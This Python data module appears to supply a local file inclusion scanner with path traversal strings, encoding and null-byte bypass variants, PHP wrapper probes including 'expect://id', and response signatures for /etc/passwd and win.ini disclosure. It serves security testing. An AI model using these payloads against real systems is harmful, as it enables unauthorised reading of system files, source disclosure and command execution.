"""Local File Inclusion / path traversal payloads and response indicators.

Consumed by tools/lfi.py:
  TRAVERSAL    - path traversal probe strings
  PHP_WRAPPERS - php:// wrapper probes (base64 source disclosure)
  INDICATORS   - response-body signatures proving file disclosure
"""

# ---------------------------------------------------------------------------
# Response indicators (substring match on the raw response body)
# ---------------------------------------------------------------------------

INDICATORS = {
    # /etc/passwd and friends. "root:x:0:0:" is the classic give-away; the
    # others cover minimal containers where root has no shell entry.
    "unix": [
        "root:x:0:0:",
        "root:!:0:0:",
        "daemon:x:",
        "bin:x:2:2:",
        "nobody:x:",
        "[boot loader]",        # boot.ini on Windows-ish mounts
    ],
    # win.ini / boot.ini / SAM-adjacent artefacts.
    "windows": [
        "[fonts]",
        "[extensions]",
        "[mci extensions]",
        "[files]",
        "[operating systems]",
        "for 16-bit app support",
    ],
    # php://filter/convert.base64-encode of /etc/passwd always starts with
    # the base64 of "root" -> "cm9vd". Its presence means the wrapper
    # executed and returned encoded source.
    "php_base64": "cm9vd",
}

# ---------------------------------------------------------------------------
# Path traversal probes
# ---------------------------------------------------------------------------

TRAVERSAL = [
    # Classic Unix
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../../../../../etc/passwd",
    "../../../../../../../../etc/passwd",
    "/etc/passwd",
    # Filter-bypass variants
    "....//....//....//....//etc/passwd",
    "....//....//....//etc/passwd",
    "..\\..\\..\\..\\etc\\passwd",
    # URL / double-URL encoding
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    # Null-byte truncation (legacy PHP)
    "../../../../etc/passwd%00",
    "../../../../etc/passwd%00.jpg",
    # Windows targets
    "..\\..\\..\\..\\windows\\win.ini",
    "../../../../windows/win.ini",
    "..%5c..%5c..%5cwindows%5cwin.ini",
    "C:\\Windows\\win.ini",
    "C:/Windows/win.ini",
]

# ---------------------------------------------------------------------------
# PHP wrapper probes (source disclosure via base64 filter)
# ---------------------------------------------------------------------------

PHP_WRAPPERS = [
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=../index.php",
    "php://filter/read=convert.base64-encode/resource=/etc/passwd",
    "pHp://filter/convert.base64-encode/resource=/etc/passwd",
    "php://input",
    "expect://id",
]
